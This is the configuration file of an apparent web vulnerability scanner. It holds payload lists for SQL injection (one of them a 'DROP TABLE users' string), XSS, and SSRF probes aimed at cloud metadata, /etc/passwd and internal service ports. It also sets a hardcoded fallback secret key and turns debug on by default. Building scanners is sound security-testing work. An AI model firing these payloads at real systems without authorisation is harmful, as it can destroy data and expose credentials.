import os

SECRET_KEY = os.environ.get("SECRET_KEY", "autovulnx-secret-2024")
DEBUG = os.environ.get("DEBUG", "true").lower() == "true"
HOST = os.environ.get("HOST", "127.0.0.1")
PORT = int(os.environ.get("PORT", 5000))
VERSION = "1.0.0"

SCAN_TIMEOUT = 10        # seconds per request
MAX_CRAWL_DEPTH = 2      # link crawl depth
MAX_URLS = 50            # max URLs to scan per target
MAX_PARAMS = 20          # max params to test per URL
REQUEST_DELAY = 0.3      # delay between requests (seconds)

SQLI_PAYLOADS = [
    "'", '"', "' OR '1'='1", "' OR 1=1--", '" OR "1"="1',
    "' AND SLEEP(3)--", "1; DROP TABLE users--",
    "' UNION SELECT NULL--", "' UNION SELECT NULL,NULL--",
    "admin'--", "1' ORDER BY 1--", "1' ORDER BY 2--",
]

SQLI_ERRORS = [
    "you have an error in your sql syntax",
    "warning: mysql", "unclosed quotation mark",
    "quoted string not properly terminated",
    "pg::syntaxerror", "syntax error at or near",
    "ora-01756", "microsoft ole db provider for sql server",
    "odbc sql server driver", "sqlite3.operationalerror",
    "unterminated string literal", "sqlexception",
    "sql syntax", "mysql_fetch", "mysql_num_rows",
    "supplied argument is not a valid mysql",
    "invalid query", "sql error", "database error",
]

XSS_PAYLOADS = [
    '<script>alert("XSS")</script>',
    '"><script>alert(1)</script>',
    "'><script>alert(1)</script>",
    '<img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
    '"><img src=x onerror=alert(1)>',
    "javascript:alert(1)",
    '<body onload=alert(1)>',
    '"><body onload=alert(1)>',
    '<iframe src="javascript:alert(1)">',
]

SSRF_PAYLOADS = [
    "http://127.0.0.1/",
    "http://localhost/",
    "http://169.254.169.254/latest/meta-data/",
    "http://0.0.0.0/",
    "http://[::1]/",
    "http://192.168.0.1/",
    "http://10.0.0.1/",
    "http://172.16.0.1/",
    "file:///etc/passwd",
    "http://127.0.0.1:22/",
    "http://127.0.0.1:3306/",
    "dict://127.0.0.1:6379/",
]

SSRF_INDICATORS = [
    "root:", "daemon:", "nobody:",         # /etc/passwd
    "ami-id", "instance-id", "hostname",  # AWS metadata
    "ssh-rsa", "ecdsa-sha2",              # SSH banners
    "220 ", "530 ", "220-",              # FTP/SMTP banners
    "redis_version", "tcp_port",          # Redis
    "mysql", "mariadb",                   # DB banners
    "connection refused", "reset by peer",
]

USER_AGENT = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/120.0.0.0 Safari/537.36"
)